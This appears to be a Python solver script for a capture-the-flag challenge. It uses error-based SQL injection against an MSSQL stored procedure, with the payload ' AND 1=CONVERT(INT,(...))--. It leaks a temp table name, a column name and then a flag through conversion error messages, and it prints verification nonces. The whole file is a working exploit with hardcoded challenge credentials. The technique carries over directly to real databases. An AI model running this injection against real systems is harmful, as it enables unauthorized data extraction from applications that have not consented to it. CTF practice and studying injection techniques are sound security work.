#!/usr/bin/env python3
import os
import re
import secrets
import sys

import pymssql


HOST = os.environ.get("MSSQL_HOST", "challenges.ringzer0ctf.com")
PORT = int(os.environ.get("MSSQL_PORT", "10361"))
USER = os.environ.get("MSSQL_USER", "worker")
PASSWORD = os.environ.get("MSSQL_PASSWORD", "NorthSec2023!")


def connect():
    return pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        charset="UTF-8",
        as_dict=False,
    )


def leak_expr(expr):
    payload = f"' AND 1=CONVERT(INT,({expr}))--"
    with connect() as conn:
        cur = conn.cursor()
        try:
            cur.execute("EXEC god.dbo.ErrorSQLi @username=%s, @password=%s", (payload, "x"))
            cur.fetchall()
        except Exception as exc:
            text = repr(exc)
            match = re.search(r"(?:n?varchar) value '([^']*)'", text)
            if match:
                return match.group(1)
            raise RuntimeError(text)
    raise RuntimeError("payload did not produce conversion leak")


def main():
    nonce = "nonce-" + secrets.token_hex(8)
    print(f"VERIFY_NONCE_START {nonce}")

    column = leak_expr("SELECT TOP 1 name FROM tempdb.sys.columns ORDER BY object_id DESC")
    table = leak_expr(
        f"SELECT TOP 1 OBJECT_NAME(object_id,2) FROM tempdb.sys.columns WHERE name='{column}'"
    )
    short_table = table.split("_" * 10)[0]
    flag = leak_expr(f"SELECT TOP 1 [{column}] FROM [{short_table}]")

    if not re.fullmatch(r"FLAG-[A-Za-z0-9_-]+", flag):
        raise RuntimeError(f"bad flag shape: {flag!r}")

    print(f"VERIFY_FLAG {flag}")
    print(f"VERIFY_NONCE_END {nonce}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
